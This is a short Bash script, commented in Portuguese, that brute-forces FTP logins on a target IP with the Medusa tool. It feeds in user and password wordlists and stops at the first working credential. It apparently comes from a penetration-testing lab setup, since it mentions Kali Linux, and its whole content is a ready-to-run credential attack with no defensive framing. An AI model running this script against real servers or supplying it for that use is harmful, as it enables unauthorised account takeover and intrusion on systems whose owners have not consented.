#!/usr/bin/env bash
#
# Força bruta em FTP com Medusa.
# Uso: ./ataque_ftp_medusa.sh <IP_ALVO>
#
# Requer: medusa instalado (Kali Linux já traz por padrão).

set -euo pipefail

ALVO="${1:?Informe o IP do alvo. Uso: $0 <IP_ALVO>}"
USUARIOS="$(dirname "$0")/../wordlists/usuarios.txt"
SENHAS="$(dirname "$0")/../wordlists/senhas.txt"

echo "== Força bruta FTP em $ALVO =="
medusa -h "$ALVO" -U "$USUARIOS" -P "$SENHAS" -M ftp -f -v 6
